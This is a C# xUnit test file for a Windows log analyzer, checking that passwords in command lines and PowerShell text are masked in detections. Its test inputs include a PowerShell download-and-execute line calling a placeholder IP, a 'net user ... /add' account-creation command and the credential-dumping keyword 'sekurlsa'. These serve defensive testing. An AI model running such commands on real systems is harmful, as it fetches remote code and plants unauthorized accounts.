using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Core.Services.Network;
using LogAnalyzer.Infrastructure;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>A password is masked before a text is cut.</summary>
    public class SessionReview06SecretTests
    {
        private const string Sys = @"C:\Windows\System32\";
        [Theory]
        [InlineData("tool.exe -p Parola123!")]
        [InlineData("tool.exe -p 'Parola123! doi'")]
        [InlineData("tool.exe /pass:Parola123!")]
        [InlineData("sqlcmd \"Server=x;password=Parola123!;\"")]
        [InlineData("$password = 'Parola123!'")]
        [InlineData("ConvertTo-SecureString 'Parola123!' -AsPlainText -Force")]
        [InlineData("ConvertTo-SecureString -AsPlainText -Force -String 'Parola123!'")]
        [InlineData("ConvertTo-SecureString -String \"Parola123!\" -Force")]
        [InlineData("'Parola123!' | ConvertTo-SecureString -AsPlainText -Force")]
        [InlineData("net user admin Parola123! /add")]
        [InlineData("net user admin 'Parola123!' /add")]
        [InlineData("curl https://ion:Parola123!@host/x")]
        [InlineData("curl https://ion:Pa@Parola123!@host/x")]
        public void The_usual_forms_are_masked(string text) => Assert.DoesNotContain("Parola123!", EventFacts.Shown(text));

        [Fact]
        public void A_variable_read_from_the_user_is_not_taken_for_a_password() => Assert.Equal("$password = Read-Host", EventFacts.Shown("$password = Read-Host"));

        [Fact]
        public void A_fragment_cut_inside_the_call_does_not_show_the_password()
        {
            // the fragment starts 40 characters before the hit: here, between the call and its text
            var script = new string(' ', 200) + "$s = ConvertTo-SecureString 'Parola123!' -AsPlainText -Force\n" + "; iex (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')";
            for (int pad = 0; pad < 80; pad++)
            {
                var text = "ConvertTo-SecureString 'Parola123!' -AsPlainText -Force;" + new string(' ', pad) + "iex (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')";
                var hit = EventRules.JudgeScript(text)!;
                Assert.DoesNotContain("arola123", hit.Item);
            }
            Assert.DoesNotContain("arola123", EventRules.JudgeScript(script)!.Item);
        }

        [Fact]
        public void The_yara_fragment_is_masked_before_it_is_cut()
        {
            for (int pad = 0; pad < 80; pad++)
            {
                var e = Script("ConvertTo-SecureString 'Parola123!' -AsPlainText -Force;" + new string(' ', pad) + "sekurlsa");
                foreach (var issue in new AnalysisEngine().AnalyzeEvents([e])) Assert.DoesNotContain("arola123", issue.Explanation);
            }
        }
    }
}
